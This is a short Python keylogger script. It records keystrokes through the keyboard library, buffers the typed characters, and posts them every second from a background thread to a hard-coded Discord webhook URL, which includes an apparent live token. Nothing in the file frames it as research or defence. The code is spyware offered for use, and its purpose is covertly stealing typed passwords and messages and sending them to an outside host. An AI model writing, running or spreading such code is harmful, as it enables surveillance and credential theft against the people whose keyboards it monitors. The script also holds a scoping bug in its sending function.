import keyboard
import requests
import threading
import time

# Replace with your actual webhook URL
WEBHOOK_URL = "https://discord.com/api/webhooks/1473026347084419082/10wuyOB3vHEtnMAX0eiRqWeQZb03YJkC8r140b8BdppuiuwY6KXqq0fsDe9RvQgRPihg"

def log_key(e):
    if e.event_type == "down":
        # Check for special keys
        if e.name in ["esc", "enter", "shift", "ctrl", "alt"]:
            return
        # Log normal keys
        if e.name not in ["backspace", "tab", "space", "enter"]:
            global logged_data
            logged_data += e.name

def send_data():
    while True:
        if logged_data:
            payload = {"content": logged_data}
            requests.post(WEBHOOK_URL, json=payload)
            logged_data = ""
        time.sleep(1)

# Initialize
logged_data = ""
keyboard.on_press(log_key)
threading.Thread(target=send_data, daemon=True).start()
keyboard.wait("esc")  # Press ESC to exit
